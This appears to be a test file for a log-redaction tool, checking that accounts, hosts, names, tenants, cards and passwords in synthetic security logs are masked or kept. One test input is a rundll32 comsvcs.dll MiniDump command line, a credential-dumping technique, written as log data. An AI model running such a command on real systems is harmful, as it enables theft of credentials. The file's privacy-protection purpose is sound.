    gone: ['southridge', 'fin-lt-33'], keep: ['"@type":"type.googleapis.com/google.cloud.audit.AuditLog"', '/zones/us-central1-a/instances/', '"zone":"us-central1-a"', 'Regions: europe-west1-b, asia-southeast1, us-east-1a, us-central1'],
    must: [/instances\/HOST_\d+"/] },
  { name: 'R19.6 near miss: a package name holding a word of the case is still a domain (only a Google type URL\'s type stays)',
    input: 'Customer: Contoso\nThe class com.contoso.app.MainActivity crashed.', gone: ['contoso'], keep: ['.MainActivity crashed.'] },
  { name: 'R19.7 CloudTrail: the session of an assumed role is the caller\'s account (USER), also at the end of principalId; an instance id there stays CLOUD',
    input: '{"userIdentity":{"type":"AssumedRole","principalId":"AROAQHLXZYIRZPUXMTVJS:emily.avraham","arn":"arn:aws:sts::123456789012:assumed-role/SecOps-Admin/emily.avraham","accountId":"123456789012"}}\narn:aws:sts::123456789012:assumed-role/EC2Role/i-0abc1234def123401',
    gone: ['emily.avraham', '123456789012', 'i-0abc1234def123401'], must: [/"principalId":"AROAQHLXZYIRZPUXMTVJS:(USER_\d+)","arn":"arn:aws:sts::CLOUD_\d+:assumed-role\/[A-Z]+_\d+\/\1"/, /assumed-role\/CLOUD_\d+\/CLOUD_\d+$/] },
  { name: 'R19.8 a Windows path in JSON (each backslash doubled): its folders are no UNC host, the profile folder is the account; a real UNC path stays HOST, in JSON and plain',
    input: '{"CommandLine":"rundll32.exe C:\\\\Windows\\\\System32\\\\comsvcs.dll, MiniDump 624 C:\\\\Users\\\\llefebvre\\\\AppData\\\\Local\\\\Temp\\\\out.dmp full","Share":"\\\\\\\\filesrv03\\\\share"}\nnet use Z: \\\\fs01\\share',
    gone: ['llefebvre', 'filesrv03', 'fs01'], keep: ['\\\\AppData\\\\Local\\\\Temp\\\\out.dmp full', 'C:\\\\Windows\\\\System32\\\\comsvcs.dll'], mustNot: [/HOST_\d+\\\\\\\\Local/] },
  { name: 'R19.9 Linux auth.log: a PAM tag stays (pam_unix(passwd:chauthtok)), the account after "password changed for", "session opened for user" and "New session … of user" is USER; a real password label is still SECRET',
    input: 'Nov 23 03:32:58 nor-tlv-rds3 passwd[4822]: pam_unix(passwd:chauthtok): password changed for watanabe30\nNov 23 03:33:01 nor-tlv-rds3 sshd[2328]: pam_unix(sshd:session): session opened for user jmoreau(uid=1001) by (uid=0)\nNov 23 03:33:02 nor-tlv-rds3 systemd-logind[4253]: New session 36 of user s.moreau.\npasswd: Hunter2Secret!',
    gone: ['watanabe30', 'jmoreau', 's.moreau', 'Hunter2Secret'], keep: ['pam_unix(passwd:chauthtok): password changed for USER_', 'pam_unix(sshd:session): session opened for user USER_'], must: [/^passwd: SECRET_\d+$/m] },
  { name: 'R19.10 Splunk results: the JSON keys host and dest and a dest column (beside src) are HOST; a dotted name, a path and an IP there stay the other passes\'',
    input: '{"result":{"_time":"2026-11-17T02:35:00.000+02:00","host":"dc02","source":"WinEventLog:Security","dest":"it-jumpbox","user":"jroe"}}\n{"host": "www.contoso.com", "dest": "/var/backup", "host2": "x"}\n\n_time,host,src,dest,action\n2026-11-20T06:50:20.000+0200,dc03,' + ip4(10, 1, 2, 3) + ',hr-jumpbox,success',
    gone: ['dc02', 'it-jumpbox', 'dc03', 'hr-jumpbox', 'contoso'], keep: ['"dest": "/var/backup"', '"source":"WinEventLog:Security"'] },
  { name: 'R19.11 RFC 5424 syslog: the field after the version and time is the host name whatever its shape; "-" (its nil value) and localhost stay',
    input: '<134>1 2026-11-16T09:13:19Z hr-laptop vpnd 2901 AUTH [meta sequenceId="105"] user=paulw result=success\n<165>1 2026-11-23T01:29:47.003Z - myapp 3318 - - started\n<165>1 2026-11-23T01:29:48.003Z localhost myapp 3318 - - started',
    gone: ['hr-laptop', 'paulw'], keep: ['Z - myapp 3318 - - started', 'Z localhost myapp'] },
  { name: 'R19.12 IIS W3C log: the #Fields line stays, its cs-username and s-computername columns are read (DOMAIN\\user as DOMAIN_nn\\USER_nn, "-" stays)',
    input: '#Software: Microsoft Internet Information Services 10.0\n#Fields: date time s-sitename s-computername s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip sc-status sc-substatus sc-win32-status time-taken\n' +
      '2026-11-07 10:03:45 W3SVC1 web-hr-prod ' + ip4(10, 1, 2, 3) + ' POST /owa/auth.owa - 443 brenner85 ' + ip4(10, 2, 3, 4) + ' 302 0 0 285\n2026-11-07 10:02:16 W3SVC1 web-hr-prod ' + ip4(10, 1, 2, 3) + ' POST /owa/auth.owa - 443 WWIIMP\\petra.keller 203.0.113.96 200 0 0 741\n2026-11-07 10:02:17 W3SVC1 web-hr-prod ' + ip4(10, 1, 2, 3) + ' GET /favicon.ico - 443 - 203.0.113.96 200 0 0 7',
    gone: ['web-hr-prod', 'brenner85', 'WWIIMP', 'petra.keller'], keep: ['#Fields: date time s-sitename s-computername s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip sc-status sc-substatus sc-win32-status time-taken', ' GET /favicon.ico - 443 - 203.0.113.96'],
    must: [/ (DOMAIN_\d+)\\USER_\d+ 203/] },
  { name: 'R19.13 a firewall export: DOMAIN\\user in a Source User column is DOMAIN_nn\\USER_nn, the same USER as the account alone; Device Name is HOST',
    input: 'Receive Time,Serial #,Type,Source address,Rule,Source User,Destination User,Application,Action,Device Name\n2026/11/07 10:01:31,012345678901,TRAFFIC,' + ip4(10, 1, 2, 3) + ',Allow-Outbound,LITWA\\aabergil,,ssl,allow,fw09\nThe user aabergil was then reset.',
    gone: ['LITWA', 'aabergil', 'fw09'], keep: ['Allow-Outbound', ',ssl,allow,'], must: [/,(DOMAIN_\d+)\\(USER_\d+),,ssl,allow,HOST_\d+\nThe user \2 was then reset\./] },
  { name: 'R19.14 a firewall threat log\'s direction stays (client-to-server, server-to-client)',
    input: 'direction=client-to-server; reverse=server-to-client; name=srv-web-01', keep: ['direction=client-to-server; reverse=server-to-client;'], gone: ['srv-web-01'] },
  { name: 'R19.15 a time in milliseconds or a 64-bit id that passes Luhn is no card (the JSON number stays valid); real cards are still CARD',
    input: '{"eventCreationTime": 1794045722714, "uniqueQualifier": "-447395551960365771"}\ncard 4111 1111 1111 1111 and 4222222222222',
    keep: ['"eventCreationTime": 1794045722714', '"uniqueQualifier": "-447395551960365771"'], gone: ['4111 1111 1111 1111', '4222222222222'],
    check: out => { try { JSON.parse(out.split('\n')[0]); return ''; } catch (e) { return 'the JSON line no longer parses'; } } },
];
// Two leftover leaks (R19, 1.15.8): the gaps table's row of 11 Nov 2026 (User: First Last followed by prose) and "For Naor" 8 of 1.15.7
// (a date-stamped value after Source:, Target: or Destination:).
const R19_LEFT = [
  { name: 'R19.L1 User: First Last followed by prose on its line is one NAME token for the full name (USER_01 Baker before)',
    input: 'User: Grace Baker logged on at 10:02, then Grace Baker reset her password.\nAccount: Omer Katz was locked out after 5 attempts\nUser: Dana Levi\'s laptop was isolated',
    gone: ['Grace', 'Baker', 'Omer', 'Katz', 'Dana', 'Levi'],
    must: [/^User: (NAME_\d+) logged on at 10:02, then \1 reset her password\.\nAccount: NAME_\d+ was locked out after 5 attempts\nUser: NAME_\d+'s laptop was isolated$/], roundTrip: true },
  { name: 'R19.L1 near misses: an account before prose is USER as before; a product or a built-in account before prose stays',
    input: 'User: jroe logged on\nUser: Admin Console opened\nUser: SYSTEM logged on', must: [/^User: USER_\d+ logged on\nUser: Admin Console opened\nUser: SYSTEM logged on$/] },
  { name: 'R19.L2 a date-stamped value after Source:, Target: or Destination: is HOST when what follows its date is host-shaped, in a JSON key too, and the same value in prose of that paste keeps the token',
    input: 'Source: 2023-05-05-kestrel-lantern-1\nTarget: 2024-01-15-dc01\nDestination - 2025-01-17-heron-gate-3 (blocked)\n{"source": "2026-03-09-amber-field-2"}\nThe sample 2023-05-05-kestrel-lantern-1 ran there.',
    gone: ['kestrel', 'dc01', 'heron', 'amber'], must: [/^Source: (HOST_\d+)\n[\s\S]*The sample \1 ran there\.$/] },
  { name: 'R19.L2 near misses: no host shape after the date, another label before Source, and a date-stamped label in prose alone stay readable',
    input: 'Source: 2023-05-05-report\nTarget: 2023-05-05-kestrel-lantern\nEvent source: 2023-05-05-kestrel-lantern-1\nSample 2024-11-02-otter-rain-12 was detonated.\nSource: email from 2025-01-17-heron-gate-3', exact: true },
];
// The independent review of 1.15.8 (12 Nov 2026), on the R19 part: values 1.15.7 masked that the R19 part showed (the four vendors'
// domains made public as suffixes, the UNC rule after a label's colon, the PAM tag rule, a JSON key ending in ".domain", the card issuer
// rule under a card label), the leftover leak's other shapes (a surname after a particle, a hyphenated first name, a time after the
// name) and public field names of the same tools that the general formats part does not generate. Each both ways.
const RV158 = [
  { name: 'RV158.1 a tenant in front of a security vendor\'s domain is the customer\'s and stays masked (an XSIAM or Cortex tenant, a Prisma Access tenant, any other label), as in 1.15.7',
    input: 'Incident link: https://contoso-mdr.xdr.eu.paloaltonetworks.com/incident-view?caseId=1234\nTenant: northwind.xdr.us.paloaltonetworks.com\nPrisma: https://fabrikam.prismaaccess.paloaltonetworks.com/\nPortal: https://kestrel.fortinet.com/ and fgt-hq.fortinet.com\nHost Name: contoso.crowdstrike.com',
    gone: ['contoso-mdr', 'northwind', 'fabrikam', 'kestrel', 'fgt-hq', 'contoso.crowdstrike'] },
  { name: 'RV158.1 near miss: the vendors\' own consoles and public sites stay public (the ids in a console link\'s path are still masked)',
    input: 'https://falcon.crowdstrike.com/activity/detections/detail/' + R19_AID + '/12763324733\nhttps://falcon.us-2.crowdstrike.com/hosts/hosts\nhttps://docs.paloaltonetworks.com/pan-os/11-1\nhttps://threatvault.paloaltonetworks.com/?query=86000\nhttps://www.fortiguard.com/encyclopedia/ips/12345\nhttps://docs.fortinet.com/document/fortigate',
    keep: ['https://falcon.crowdstrike.com/activity/detections/detail/', 'https://falcon.us-2.crowdstrike.com/hosts/hosts', 'https://docs.paloaltonetworks.com/pan-os/11-1', 'https://threatvault.paloaltonetworks.com/', 'https://www.fortiguard.com/encyclopedia/ips/', 'https://docs.fortinet.com/document/fortigate'],
    gone: [R19_AID] },
  { name: 'RV158.2 a UNC host after a label\'s colon is HOST again (Object Name:\\\\nas07\\backup), as after a drive written before a UNC path; a JSON path\'s folders still are not',
    input: 'Object Name:\\\\nas07\\backup\nShare:\\\\fs01\\data\nnet use Z:\\\\nas08\\data\n{"cmd":"C:\\\\Users\\\\jdoe\\\\AppData\\\\Local\\\\Temp\\\\x.exe","p":"D:\\\\Shares\\\\Finance"}',
    gone: ['nas07', 'fs01', 'nas08', 'jdoe'], keep: ['\\\\AppData\\\\Local\\\\Temp\\\\x.exe', 'D:\\\\Shares\\\\Finance'] },
  { name: 'RV158.3 a password that starts with a PAM word and a bracket is still a password; the PAM tag inside pam_unix(…) stays',
    input: 'Password: session)Qx91!\npasswd:auth)zz9Lk\nPassword: password)Winter2026\nNov 10 10:00:01 web01 passwd[123]: pam_unix(passwd:chauthtok): password changed for jroe',
    gone: ['Qx91', 'zz9Lk', 'Winter2026', 'jroe'], keep: ['pam_unix(passwd:chauthtok): password changed for '] },
  { name: 'RV158.4 a JSON key ending in ".domain" is no domain only when it is a schema\'s key (user.domain, source.domain); a domain written as a key is still masked',
    input: '{"contoso.domain": {"dc": "dc01"}, "corp.fabrikam.domain": 1, "user.domain": "NWIND", "source.domain": "web01.example.org"}',
    gone: ['contoso', 'fabrikam', 'NWIND'], keep: ['"user.domain":', '"source.domain":'] },
  { name: 'RV158.5 under a card\'s own label a Luhn number is CARD whatever its first digit and length; with no label the issuer rule holds',
    input: 'Card number: 0113983734972\ncc=1860636366789\n{"cardNumber": "9000000000001", "eventCreationTime": 1794045722714}\nref 0543219876546',
    gone: ['Card number: 0113983734972', 'cc=1860636366789', '"cardNumber": "9000000000001"'], keep: ['"eventCreationTime": 1794045722714', 'ref 0543219876546'] },
  { name: 'RV158.6 User: or Account: before a full name with a particle, a hyphenated first name or a time after it: one NAME token (the surname was readable, 1.15.7 too)',
    input: 'User: Grace Baker 10:02 logged on\nUser: Ludwig van Beethoven logged on\nAccount: Anne-Marie Dupont signed in\nUser: Jean-Luc Picard logged on',
    gone: ['Grace', 'Baker', 'Ludwig', 'Beethoven', 'Anne-Marie', 'Dupont', 'Jean-Luc', 'Picard'],
    must: [/^User: NAME_\d+ 10:02 logged on\nUser: NAME_\d+ logged on\nAccount: NAME_\d+ signed in\nUser: NAME_\d+ logged on$/], roundTrip: true },
  { name: 'RV158.6 near misses: an account or a product before a number, a hyphenated first name alone, a particle with no surname',
    input: 'User: jroe 10:02 logged on\nUser: Admin Console 2 opened\nUser: SYSTEM 4624 logged on\nUser: Anne-Marie logged on',
    must: [/^User: USER_\d+ 10:02 logged on\nUser: Admin Console 2 opened\nUser: SYSTEM 4624 logged on\nUser: USER_\d+ logged on$/] },
  { name: 'RV158.7 public field names of the same tools: the Common Information Model\'s src_user, dest_user and NT domains (Splunk), FortiGate\'s dstname, ECS\'s user.target.name and user.effective.name, sshd\'s "Disconnected from user", Palo Alto\'s srcuser and dstuser with no domain',
    input: '_time,src_user,dest_user,src_nt_domain,dest_nt_domain,action\n2026-11-01T10:00:00,jroe,asmith,CONTOSO,FABRIKAM,success\n' +
      'date=2026-11-01 time=10:00:00 devname="FGT-HQ-01" srcip=192.0.2.15 dstip=192.0.2.19 dstname="dc07" action="accept"\n' +
      '{"user.name": "bwayne", "user.target.name": "cwhite", "user.effective.name": "dgreen", "event.action": "added-user-account"}\n' +
      'Nov  1 10:00:07 web01 sshd[1]: Disconnected from user efox 192.0.2.17 port 22\n' +
      '2026-01-14 08:16:12 PaloAlto TRAFFIC srcuser=fhill dstuser=gking app=ssl',
    gone: ['jroe', 'asmith', 'CONTOSO', 'FABRIKAM', 'dc07', 'bwayne', 'cwhite', 'dgreen', 'efox', 'fhill', 'gking'], keep: ['_time,src_user,dest_user,src_nt_domain,dest_nt_domain,action', '"user.target.name": ', '"event.action": "added-user-account"', 'Disconnected from user '] },
];
// Gaps of 9 to 23 Nov 2026 (two weeks of "Sanitizer:" notes from daily use, builds 1.15.0 to 1.15.8), the list
// GAPS_1123. Every value is synthetic. The groups of the notes: 1 real values left readable, 2 wrong token types and false positives,
// 3 inconsistent tokens, 4 broken structure. The 4.1 shapes come first in the code's order only because one cause (a literal \n read
// as DOMAIN\user) explains notes of groups 2 and 4 too.
const GAPS_1123 = [
  // 4.1 Line breaks written as literal \n (an export, a JSON value pasted alone, a ticket API's text): "tshaked\nHost" was DOMAIN\user
  //     (the n swallowed, the label lost), "isolated.\nContact" too, so an executable or a word before \n became DOMAIN and the word
  //     after it USER. Now a literal \n, \r\n or \t of such a text is a line break or a tab for the reading (the paste cleanup), the
  //     paste's own \n kept in the output.
  { name: 'G4.1 an export whose line breaks are literal \\n: never a DOMAIN\\user pair, the labels after them read as fields, the \\n kept in the output',
    input: 'Alert details:\\nUser: tshaked\\nHost: WS-FIN-042\\nTime: 09:14\\nDescription: The user tshaked logged on.\\nThe host WS-FIN-042 was isolated.\\nContact Tomer Levi.\\r\\nProcess: svchost.exe\\nParent: services.exe\\n\\tStatus: closed',
    gone: ['tshaked', 'WS-FIN-042', 'Tomer', 'Levi'], keep: ['svchost.exe\\nParent: services.exe\\n\\tStatus: closed', 'was isolated.\\nContact '],
    must: [/^Alert details:\\nUser: (USER_\d+)\\nHost: (HOST_\d+)\\nTime: 09:14\\nDescription: The user \1 logged on\.\\nThe host \2 was isolated\.\\nContact NAME_\d+\.\\r\\nProcess: svchost\.exe\\nParent: services\.exe\\n\\tStatus: closed$/],
    mustNot: [/\\USER_/, /DOMAIN_/], roundTrip: true },
  { name: 'G4.1 near misses: a JSON string keeps its escapes and its reading, a Windows path\'s folder after a backslash is no line break, a real DOMAIN\\user pair beside them stays one',
    input: '{"description":"Host: WS-FIN-042\\nUser: tshaked","path":"C:\\\\Users\\\\nancy\\\\new"}\nC:\\Users\\nancy\\network\\notes.txt\nAccount: CONTOSO\\nsmith\nNote: see\\nAbove',
    gone: ['tshaked', 'WS-FIN-042', 'nancy', 'nsmith'],
    must: [/^\{"description":"Host: HOST_\d+\\nUser: USER_\d+","path":"C:\\\\Users\\\\(USER_\d+)\\\\new"\}\nC:\\Users\\\1\\network\\notes\.txt\nAccount: DOMAIN_\d+\\USER_\d+\nNote: see\\nAbove$/] },
  // 1. Real values left readable.
  { name: 'G1.1 a ticket work note\'s author line (ServiceNow: date, time, a dash, the name, the note kind in brackets) is a person, a surname ending in -ed too',
    input: '2026-11-12 09:14 - Tomer Shaked (Work notes)\nChecked with the user, activity confirmed.\n2026-11-12 09:20 - Noa Shaked (Additional comments)\n12/11/2026 09:30 - Avi Peretz (Work notes)\n2026-11-12 09:35 - Lior Ben-Ami (Additional comments (Customer visible))\nWork notes - Dana Levi - 2026-11-12 09:40',
    gone: ['Tomer Shaked', 'Shaked', 'Noa', 'Avi', 'Peretz', 'Lior', 'Ben-Ami', 'Dana', 'Levi'], keep: ['(Work notes)', '(Additional comments)', '(Additional comments (Customer visible))', 'Checked with the user, activity confirmed.'],
    must: [/^2026-11-12 09:14 - NAME_\d+ \(Work notes\)\n/], roundTrip: true },
  { name: 'G1.1 near misses: a system or a team as the author stays; a dash and a time with no bracketed kind is no author line',
    input: '2026-11-12 09:14 - System (Work notes)\n2026-11-12 09:15 - Service Desk (Additional comments)\n2026-11-12 09:16 - Daily Report', exact: true },
  { name: 'G1.2 the people of a "viewing" line or a viewers list: every name of the list, not only the first',
    input: 'Also viewing: Noa Levi, Dan Katz\nViewers: Noa Levi, Ron Peretz\nYael Cohen is viewing this ticket\nAvi Peretz is viewing',
    gone: ['Noa', 'Levi', 'Dan', 'Katz', 'Ron', 'Peretz', 'Yael', 'Cohen', 'Avi'], must: [/^Also viewing: (NAME_\d+), NAME_\d+\nViewers: \1, NAME_\d+\nNAME_\d+ is viewing this ticket\nNAME_\d+ is viewing$/] },
  { name: 'G1.3 the bare handle of a DOMAIN\\user account, alone anywhere in the paste (a process row\'s brackets, a tag, a list after a plural label), is that account\'s USER token',
    input: 'Logged on: CONTOSO\\mkatz\nProcess tree: explorer.exe (mkatz) > powershell.exe (mkatz) > cmd.exe\nTags\nmkatz\nsoc_t1\nsentinel\nLogged on users: mkatz, lben-ami',
    gone: ['mkatz', 'lben-ami'], keep: ['explorer.exe', 'powershell.exe', 'soc_t1', 'sentinel'],
    must: [/^Logged on: DOMAIN_\d+\\(USER_\d+)\nProcess tree: explorer\.exe \(\1\) > powershell\.exe \(\1\) > cmd\.exe\nTags\n\1\nsoc_t1\nsentinel\nLogged on users: \1, USER_\d+$/], roundTrip: true },
  { name: 'G1.3 near misses: a handle that is an everyday or a protected word is not swept into prose; a built-in account stays as before',
    input: 'Account: CONTOSO\\backup\nThe backup completed at 09:00.\nAccount: CONTOSO\\Administrator\nThe Administrator role was used.',
    must: [/^Account: DOMAIN_\d+\\USER_\d+\nThe backup completed at 09:00\.\nAccount: DOMAIN_\d+\\Administrator\nThe Administrator role was used\.$/] },
  { name: 'G1.4 a person\'s name followed by the account in brackets: the account is USER, linked to the person',
    input: 'Alert: Suspicious activity by Tomer Levi (tshaked) on WS-FIN-042\nInitiated by: Tomer Levi\nOwner: Dana Katz (dkatz2)',
    gone: ['Tomer', 'Levi', 'tshaked', 'Dana', 'Katz', 'dkatz2'], must: [/^Alert: Suspicious activity by (NAME_\d+) \((USER_\d+)\) on HOST_\d+\nInitiated by: \1\nOwner: NAME_\d+ \(USER_\d+\)$/],
    check: (out, rows) => { const u = rows.find(r => r.key === 'tshaked'), p = rows.find(r => r.key === 'tomer levi'); return u && p && u.related === p.token ? '' : 'account not linked to the person: ' + JSON.stringify([u, p]); } },
  { name: 'G1.4 near misses: a department, a role or a word in the brackets stays',
    input: 'Reviewed by Tomer Levi (Finance) on Monday\nApproved by Dana Katz (team lead)\nSeen by Avi Peretz (admin)', gone: ['Tomer', 'Levi', 'Dana', 'Katz', 'Avi', 'Peretz'], keep: ['(Finance)', '(team lead)', '(admin)'] },
  { name: 'G1.5 a greeting in Hebrew, Danish or Dutch before a first name: the name is masked as after Hello; Danish and Norwegian names with ø, æ and å are names',
    input: 'שלום משה,\nזיהינו התחברות חשודה לחשבון שלך.\nבברכה,\nיעל כהן\n\nHej Søren,\nVi har talt med Mikkel Jensen og Søren Kjær om sagen. Brugeren Mette Østergaard bekræftede.\nMed venlig hilsen\nSøren\n\nHoi Daan,\nKære Anders,',
    gone: ['משה', 'יעל', 'כהן', 'Søren', 'Mikkel', 'Jensen', 'Kjær', 'Mette', 'Østergaard', 'Daan', 'Anders'], keep: ['שלום ', 'זיהינו התחברות חשודה לחשבון שלך.', 'Hej ', 'Med venlig hilsen', 'Hoi ', 'Kære '],
    must: [/Hej (NAME_\d+),\nVi har talt med NAME_\d+ og \1 om sagen\. Brugeren NAME_\d+ bekræftede\.\nMed venlig hilsen\n\1\n/] },
  { name: 'G1.5 near misses: a Hebrew greeting to a team or with an everyday word stays; "Hej" before a plain word stays',
    input: 'שלום צוות,\nשלום רב,\nהיי חברים,\nHej team,\nHej igen,', exact: true },
  { name: 'G1.6 "Managed by <Org>" (a ticket header or an alert\'s header) names the customer: ORG, the words after it too',
    input: 'Managed by Northwind Traders\nManaged by: Fabrikam Security\nManaged by Contoso Ltd. · Incident #4412\nScanning Northwind Traders mailboxes',
    gone: ['Northwind', 'Fabrikam', 'Contoso'], keep: ['Managed by ', 'Ltd. · Incident #4412', ' mailboxes'], must: [/^Managed by (ORG_\d+)\nManaged by: ORG_\d+\nManaged by ORG_\d+ Ltd\. · Incident #4412\nScanning \1 mailboxes$/] },
  { name: 'G1.6 near miss: "managed by" in prose before a role or a product stays',
    input: 'The device is managed by Intune.\nAccess is managed by the IT team.\nManaged by policy', exact: true },
  { name: 'G1.7 a signature block\'s company line after a department line, and a one-line signature "Name | Title | Company"',
    input: 'Best regards,\nDana Levi\nSecurity Operations Center\nNorthwind Traders\n+972-3-555-0100\n\nTomer Shaked | SOC Analyst | Northwind Traders\nAvi Peretz | Team Lead, SOC | Fabrikam Ltd.',
    gone: ['Dana', 'Levi', 'Northwind', 'Tomer', 'Shaked', 'Avi', 'Peretz', 'Fabrikam'], keep: ['Security Operations Center', 'SOC Analyst', 'Team Lead, SOC', 'Best regards,'],
    must: [/^Best regards,\nNAME_\d+\nSecurity Operations Center\n(ORG_\d+)\nPHONE_\d+\n\nNAME_\d+ \| SOC Analyst \| \1\nNAME_\d+ \| Team Lead, SOC \| ORG_\d+ Ltd\.$/] },
  { name: 'G1.7 near misses: a department or a team line under a team signature stays; a pipe line of fields is no signature',
    input: 'Regards,\nThe SOC team\nSecurity Operations Center\n\nSeverity | High | Open', exact: true },
  { name: 'G1.8 the quoted value of a query filter (KQL, XQL, Lucene) is typed by its field name: an account, a host (a prefix too), a domain; an FQDN in a host filter splits as a host field does',
    input: '| where AccountName =~ "tshaked"\n| where InitiatingProcessAccountDomain == "northwind"\n| where DeviceName startswith "ws-fin"\n| where DeviceName in ("ws-fin-042", "WS-FIN-043.corp.northwind.com")\n| where AccountUpn endswith "@northwind.com"\nfilter: user.name:"tshaked" and host.name:"ws-fin-042"\nagent_hostname = "ws-fin-042" and actor_effective_username contains "tshaked"',
    gone: ['tshaked', 'northwind', 'ws-fin'],
    must: [/^\| where AccountName =~ "(USER_\d+)"\n\| where InitiatingProcessAccountDomain == "DOMAIN_\d+"\n\| where DeviceName startswith "HOST_\d+"\n\| where DeviceName in \("(HOST_\d+)", "HOST_\d+\.DOMAIN_\d+"\)\n\| where AccountUpn endswith "@DOMAIN_\d+"\nfilter: user\.name:"\1" and host\.name:"\2"\nagent_hostname = "\2" and actor_effective_username contains "\1"$/] },
  { name: 'G1.8 near misses: a filter on a schema field, a status, a product or an action keeps its value',
    input: '| where ActionType == "ProcessCreated"\n| where Severity in ("High", "Medium")\n| where FileName =~ "powershell.exe"\n| where OSPlatform == "Windows11"\nevent.action:"user_login" and status:"failure"', exact: true },
  { name: 'G1.8 a script\'s tenant: the customer\'s name alone in quotes after a tenant parameter, with the organization known, is the organization\'s token',
    input: 'Customer: Northwind Traders\n$tenant = "northwind"\nConnect-AzAccount -Tenant "northwind.onmicrosoft.com"\nConnect-MgGraph -TenantId "northwind.onmicrosoft.com"',
    gone: ['northwind'], must: [/^Customer: (ORG_\d+)\n\$tenant = "(?:ORG|DOMAIN)_\d+"\nConnect-AzAccount -Tenant "(DOMAIN_\d+)"\nConnect-MgGraph -TenantId "\2"$/] },
  { name: 'G1.9 a device label\'s value named after its owner (an account handle or a first name of the paste with a device word) is HOST, also with no digit',
    input: 'User: tshaked\nOwner: Tomer Levi\nDevice: tshaked-mbp\nDevice name: tomer-pc\nDevice: TSHAKED-LAPTOP\nDevice: iPhone 15 Pro\nDevice: Windows 11 Pro',
    gone: ['tshaked', 'tomer', 'Tomer', 'Levi', 'TSHAKED'], keep: ['Device: iPhone 15 Pro', 'Device: Windows 11 Pro'], must: [/\nDevice: HOST_\d+\nDevice name: HOST_\d+\nDevice: HOST_\d+\n/] },
  { name: 'G1.10 agent, host and endpoint ids (32 or 40 hex) and a PUID (16 hex) after their keys are GUID tokens, with the Hashes option off; a file hash stays',
    input: '"puid": "10032001A1B2C3D4"\nPUID: 1003BFFD9A1B2C3D\nAgentId: 3f2a9b8c7d6e5f4a3b2c1d0e9f8a7b6c5d4e3f2a\nagent_id=9e8d7c6b5a4f3e2d1c0b9a8f7e6d5c4b3a2f1e0d\nHost ID: 7a6b5c4d3e2f1a0b9c8d7e6f5a4b3c2d\nhost_id: 5d4c3b2a1f0e9d8c7b6a5f4e3d2c1b0a9f8e7d6c\n"endpoint_id": "1a2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d"\nSHA1: 2b2d9f0c7a2e4d58b6c1f0a9e7d2c4b8a5f31e61',
    gone: ['10032001A1B2C3D4', '1003BFFD9A1B2C3D', '3f2a9b8c7d6e5f4a3b2c1d0e9f8a7b6c5d4e3f2a', '9e8d7c6b5a4f3e2d1c0b9a8f7e6d5c4b3a2f1e0d', '7a6b5c4d3e2f1a0b9c8d7e6f5a4b3c2d', '5d4c3b2a1f0e9d8c7b6a5f4e3d2c1b0a9f8e7d6c', '1a2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d'],
    keep: ['SHA1: 2b2d9f0c7a2e4d58b6c1f0a9e7d2c4b8a5f31e61'], must: [/^"puid": "GUID_\d+"\nPUID: GUID_\d+\nAgentId: GUID_\d+\nagent_id=GUID_\d+\nHost ID: GUID_\d+\nhost_id: GUID_\d+\n"endpoint_id": "GUID_\d+"\n/] },
  { name: 'G1.11 a postal address in a signature or a footer (a street line after the name, a line that also holds the company or a phone) is ADDRESS on default settings, as a French address is',
    input: 'Kind regards,\nDana Levi\nNorthwind Traders Ltd., 12 Rothschild Blvd., Tel Aviv 6688112, Israel\nT: +972-3-555-0100\n\nNorthwind Traders | 1 Main Street, Suite 400, Springfield, IL 62704 | www.northwind.com\n\n--\nAvi Peretz\n45 Herzl St, Haifa',
    gone: ['Rothschild', '6688112', 'Main Street', '62704', 'Herzl'], keep: ['Kind regards,', 'Israel', 'T: '], must: [/ADDRESS_\d+/] },
  { name: 'G1.11 near misses: a street in prose with no signature or footer around it follows the Street addresses option (off: readable), a port or a version is no address',
    input: 'The user walked to 12 Rothschild Blvd and back.\nListening on port 62704.\nVersion 1.15.8 installed.', exact: true },
  { name: 'G1.12 a tenant in front of a SaaS suffix (SharePoint, OneDrive, Okta, Atlassian, Salesforce, Slack, Zendesk) is the customer\'s: one DOMAIN token for the host, the path kept; a OneDrive personal path\'s UPN is USER',
    input: 'https://northwind.sharepoint.com/sites/finance/x.xlsx\nhttps://northwind-my.sharepoint.com/personal/dana_levi_northwind_com/Documents/x.docx\nhttps://northwind.okta.com/app/office365\nhttps://northwind.atlassian.net/browse/SEC-1\nhttps://northwind.my.salesforce.com/001\nhttps://northwind.slack.com/archives/C01\nhttps://northwind.zendesk.com/agent/tickets/4412',
    gone: ['northwind', 'dana_levi'], keep: ['/sites/finance/x.xlsx', '/Documents/x.docx', '/app/office365', '/browse/SEC-1', '/001', '/archives/C01', '/agent/tickets/4412'],
    must: [/^https:\/\/DOMAIN_\d+\/sites\/finance\/x\.xlsx\nhttps:\/\/DOMAIN_\d+\/personal\/USER_\d+\/Documents\/x\.docx\nhttps:\/\/DOMAIN_\d+\/app\/office365\n/] },
  { name: 'G1.12 near misses: the services\' own hosts stay public',
    input: 'https://login.okta.com/\nhttps://www.atlassian.com/software/jira\nhttps://api.slack.com/methods\nhttps://login.salesforce.com/\nhttps://www.sharepoint.com/\nhttps://support.zendesk.com/hc', exact: true },
  // 2. Wrong token type or a false positive.
  { name: 'G2.1 a OneDrive or SharePoint sharing link keeps its shape: the personal path\'s UPN is USER, the sharing id SECRET, the rest of the path readable (":x:/g/personal/" was fused into one SECRET token)',
    input: 'https://contoso-my.sharepoint.com/:x:/g/personal/dana_levi_contoso_com/EaB3cD5eF7gH9iJ1kL3mN5oP7qR9sT1uV3wX5yZ7aB9cD?e=Xk9Lm2\nhttps://contoso-my.sharepoint.com/personal/dana_levi_contoso_com/_layouts/15/onedrive.aspx\nhttps://contoso.sharepoint.com/:f:/s/Finance/EkT2mN4pR8tW1xZ5cV9bN3kL7jH2gF6dS',
    gone: ['dana_levi', 'EaB3cD5eF7gH9iJ1kL3mN5oP7qR9sT1uV3wX5yZ7aB9cD', 'EkT2mN4pR8tW1xZ5cV9bN3kL7jH2gF6dS'], keep: ['/:x:/g/personal/', '?e=Xk9Lm2', '/_layouts/15/onedrive.aspx', '/:f:/s/Finance/'],
